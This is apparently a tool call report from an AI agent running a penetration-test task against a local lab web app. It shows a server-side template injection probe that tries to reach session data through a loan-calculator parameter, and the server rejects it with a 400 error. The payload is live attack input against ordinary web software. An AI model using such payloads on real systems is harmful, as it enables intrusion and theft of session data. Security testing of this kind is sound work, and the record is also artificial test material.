# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-8
- **Identifier**: session_format_user_id_test
- **Call ID**: 3JDNjXubgtl87R18bnJ3tApkxoq

## Parameters

Parameter generation took **4.56s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "session_format_user_id_test",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%print('%(user_id)s' % session)%}&payment=1&term=1",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "https": "auto",
    "redirect-times": 0,
    "show-request": "no",
    "timeout": 10
  },
  "call_expectations": "~5s; 200 with loan_principal=1 means session supports % formatting and user_id key exists (session is a valid mapping for oracle extraction); 500 means session doesn't support % format (KeyError or TypeError); 400 not-a-number means session has user_id but value is non-numeric"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%print('%(user_id)s' % session)%}&payment=1&term=1
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (346 bytes):
GET /total_loan_payments?principal=%7B%25print%28%27%25%28user_id%29s%27+%25+session%29%25%7D&payment=1&term=1 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 212ns, connect: 493.77µs, server: 2.638632ms, total: 4.31647ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 56)
[info] response packet [size:310] saved to /home/djx/yakit-projects/temp/http-response-2957093785.txt
[info] response packet (310 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 05:43:45 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.
``````````

## STDERR

(empty)
